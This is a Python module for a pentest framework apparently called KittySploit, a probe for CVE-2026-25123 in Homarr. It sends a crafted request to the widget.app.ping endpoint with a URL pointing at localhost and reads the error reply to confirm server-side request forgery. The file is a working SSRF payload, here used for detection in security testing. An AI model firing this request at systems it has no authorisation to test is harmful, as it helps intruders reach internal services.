#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-25123 — Homarr widget.app.ping SSRF."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_FAIL = (
    "/api/trpc/widget.app.ping?batch=1"
    "&input=%7B%220%22%3A%7B%22json%22%3A%7B%22url%22%3A%22http%3A%2F%2Flocalhost%3A1%2F%22%7D%7D%7D"
)


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Homarr CVE-2026-25123 SSRF probe",
        "description": "Confirms server-side fetch error for http://localhost:1/.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-25123"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-25123"],
        "tags": ["homarr", "ssrf", "cve-2026-25123", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["network_probe"],
            "chain": {
                "suggested_followups": ["scanner/http/homarr_cve_2026_25123_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request(
            "GET",
            _FAIL,
            headers={"Accept": "application/json"},
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("ping failed")
            return False
        body = r.text or ""
        if '"url":"http://localhost:1/"' not in body or '"error":"fetch failed"' not in body:
            print_error("SSRF oracle not matched")
            return False
        print_success("Homarr server-side fetch SSRF confirmed")
        self.set_info(severity="high", cve="CVE-2026-25123")
        return True